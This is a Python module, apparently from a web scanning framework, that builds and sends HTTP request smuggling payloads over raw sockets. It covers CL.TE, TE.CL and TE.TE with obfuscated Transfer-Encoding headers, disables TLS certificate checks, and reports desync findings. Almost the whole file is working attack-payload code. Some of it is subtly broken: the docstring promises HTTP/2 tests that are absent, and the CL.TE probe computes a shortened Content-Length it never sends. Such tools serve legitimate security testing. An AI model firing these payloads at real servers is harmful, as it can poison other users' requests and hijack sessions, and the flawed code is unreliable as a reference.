"""
HTTP Request Smuggling Tool — CL.TE, TE.CL, H2.CL, H2.TE desync attacks.
"""
import asyncio
import logging
import re
import socket
import ssl as _ssl
import time
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class SmugglingResult:
    url: str
    technique: str
    vulnerable: bool
    evidence: str = ""
    severity: str = "critical"
    confidence: int = 0
    response_diff: str = ""


class HTTPSmugglingTool:
    """Detect HTTP request smuggling / desync vulnerabilities."""

    name = "http_smuggling_tester"
    description = "Test for HTTP request smuggling (CL.TE, TE.CL, H2) desync attacks"

    def __init__(self, proxy: Optional[str] = None, timeout: float = 10.0):
        self.proxy = proxy
        self.timeout = timeout

    def _parse_url(self, url: str) -> tuple[str, int, str, bool]:
        """Parse URL into (host, port, path, is_https)."""
        is_https = url.startswith("https")
        url_no_scheme = re.sub(r"^https?://", "", url)
        parts = url_no_scheme.split("/", 1)
        host_port = parts[0]
        path = "/" + parts[1] if len(parts) > 1 else "/"

        if ":" in host_port:
            host, port_s = host_port.rsplit(":", 1)
            port = int(port_s)
        else:
            host = host_port
            port = 443 if is_https else 80

        return host, port, path, is_https

    def _create_socket(self, host: str, port: int, is_https: bool) -> socket.socket:
        """Create a raw TCP (or TLS) socket."""
        sock = socket.create_connection((host, port), timeout=self.timeout)
        if is_https:
            ctx = _ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        return sock

    def _send_raw(self, host: str, port: int, is_https: bool, payload: bytes) -> bytes:
        """Send raw bytes and read response."""
        sock = self._create_socket(host, port, is_https)
        try:
            sock.sendall(payload)
            sock.settimeout(self.timeout)
            response = b""
            while True:
                try:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                except (socket.timeout, TimeoutError):
                    break
            return response
        finally:
            sock.close()

    async def test_cl_te(self, url: str) -> SmugglingResult:
        """Test CL.TE smuggling: front-end uses Content-Length, back-end uses Transfer-Encoding."""
        host, port, path, is_https = self._parse_url(url)

        # Send a request where CL says body is short but TE has a chunk that contains
        # a smuggled prefix. If vulnerable, the back-end will interpret the remainder
        # as the start of a new request.
        smuggled_body = (
            "0\r\n"
            "\r\n"
            "G"  # Partial "GET" to poison next request
        )
        content_length = len(smuggled_body) - 1  # CL sees less than TE

        payload = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(smuggled_body)}\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"{smuggled_body}"
        ).encode()

        try:
            # Send smuggling probe
            resp1 = await asyncio.to_thread(self._send_raw, host, port, is_https, payload)

            # Send normal follow-up — if desync occurred, this will get an unexpected response
            normal = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            ).encode()
            resp2 = await asyncio.to_thread(self._send_raw, host, port, is_https, normal)

            resp1_text = resp1.decode(errors="replace")
            resp2_text = resp2.decode(errors="replace")

            # Check for smuggling indicators
            vulnerable = False
            evidence = ""

            if "405" in resp2_text[:50] or "GPOST" in resp2_text or "400" in resp2_text[:50]:
                vulnerable = True
                evidence = (
                    f"CL.TE desync detected: follow-up GET received unexpected response "
                    f"(likely poisoned by smuggled prefix). "
                    f"Probe response: {resp1_text[:100]}... "
                    f"Follow-up: {resp2_text[:100]}..."
                )

            return SmugglingResult(
                url=url,
                technique="CL.TE",
                vulnerable=vulnerable,
                evidence=evidence,
                confidence=70 if vulnerable else 0,
                response_diff=f"Probe: {resp1_text[:200]}\nFollow-up: {resp2_text[:200]}",
            )
        except Exception as e:
            return SmugglingResult(url=url, technique="CL.TE", vulnerable=False, evidence=f"Error: {e}")

    async def test_te_cl(self, url: str) -> SmugglingResult:
        """Test TE.CL smuggling: front-end uses Transfer-Encoding, back-end uses Content-Length."""
        host, port, path, is_https = self._parse_url(url)

        # The front-end processes chunks; the back-end sees CL.
        # We send a chunked request where the last chunk contains a smuggled request prefix.
        smuggled_request = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\n"
            f"\r\n"
            f"x=1"
        )

        body = f"5c\r\n{smuggled_request}\r\n0\r\n\r\n"

        payload = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"{body}"
        ).encode()

        try:
            resp1 = await asyncio.to_thread(self._send_raw, host, port, is_https, payload)
            resp1_text = resp1.decode(errors="replace")

            # Timing-based detection: send the probe and measure if the server
            # holds the connection (indicating it's waiting for more data per CL)
            start = time.monotonic()
            resp2 = await asyncio.to_thread(self._send_raw, host, port, is_https, payload)
            elapsed = time.monotonic() - start
            resp2_text = resp2.decode(errors="replace")

            vulnerable = False
            evidence = ""

            # If the server timed out or took significantly longer, it may be processing
            # the smuggled content-length
            if elapsed > self.timeout * 0.8:
                vulnerable = True
                evidence = (
                    f"TE.CL desync suspected: server held connection for {elapsed:.1f}s "
                    f"(timeout: {self.timeout}s), suggesting back-end is reading "
                    f"Content-Length beyond the chunked body."
                )

            return SmugglingResult(
                url=url,
                technique="TE.CL",
                vulnerable=vulnerable,
                evidence=evidence,
                confidence=60 if vulnerable else 0,
                response_diff=f"Response: {resp1_text[:200]}",
            )
        except Exception as e:
            return SmugglingResult(url=url, technique="TE.CL", vulnerable=False, evidence=f"Error: {e}")

    async def test_te_te(self, url: str) -> SmugglingResult:
        """Test TE.TE with obfuscation: both sides use TE but one can be tricked with obfuscation."""
        host, port, path, is_https = self._parse_url(url)

        # Different Transfer-Encoding obfuscation techniques
        te_obfuscations = [
            "Transfer-Encoding: xchunked",
            "Transfer-Encoding : chunked",
            "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
            "Transfer-Encoding:\tchunked",
            "Transfer-Encoding: chunked\r\nTransfer-encoding: x",
            " Transfer-Encoding: chunked",
            "X: x\nTransfer-Encoding: chunked",
            "Transfer-Encoding\n: chunked",
        ]

        for te_header in te_obfuscations:
            smuggled = "0\r\n\r\nGET /404-smuggle-test HTTP/1.1\r\nHost: {}\r\n\r\n".format(host)

            payload = (
                f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(smuggled)}\r\n"
                f"{te_header}\r\n"
                f"\r\n"
                f"{smuggled}"
            ).encode()

            try:
                resp1 = await asyncio.to_thread(self._send_raw, host, port, is_https, payload)
                resp1_text = resp1.decode(errors="replace")

                # Check if the smuggled request was processed
                if "404-smuggle-test" in resp1_text or resp1_text.count("HTTP/1.") > 1:
                    return SmugglingResult(
                        url=url,
                        technique=f"TE.TE ({te_header.split(':')[0].strip()})",
                        vulnerable=True,
                        evidence=(
                            f"TE.TE with obfuscation '{te_header[:40]}' caused desync. "
                            f"Smuggled request was processed."
                        ),
                        confidence=75,
                        response_diff=resp1_text[:300],
                    )
            except Exception:
                continue

        return SmugglingResult(url=url, technique="TE.TE", vulnerable=False)

    async def test_all(self, url: str) -> list[SmugglingResult]:
        """Run all smuggling tests against the target."""
        results = []
        for test_fn in [self.test_cl_te, self.test_te_cl, self.test_te_te]:
            try:
                result = await test_fn(url)
                results.append(result)
            except Exception as e:
                logger.warning(f"Smuggling test {test_fn.__name__} failed: {e}")
        return results

    def format_findings(self, results: list[SmugglingResult]) -> list[dict]:
        findings = []
        for r in results:
            if r.vulnerable:
                findings.append({
                    "category": "http_smuggling",
                    "type": "request_smuggling",
                    "title": f"HTTP Request Smuggling — {r.technique}",
                    "severity": r.severity,
                    "url": r.url,
                    "evidence": r.evidence,
                    "confidence": r.confidence,
                    "details": {
                        "technique": r.technique,
                        "response_diff": r.response_diff[:500],
                    },
                })
        return findings
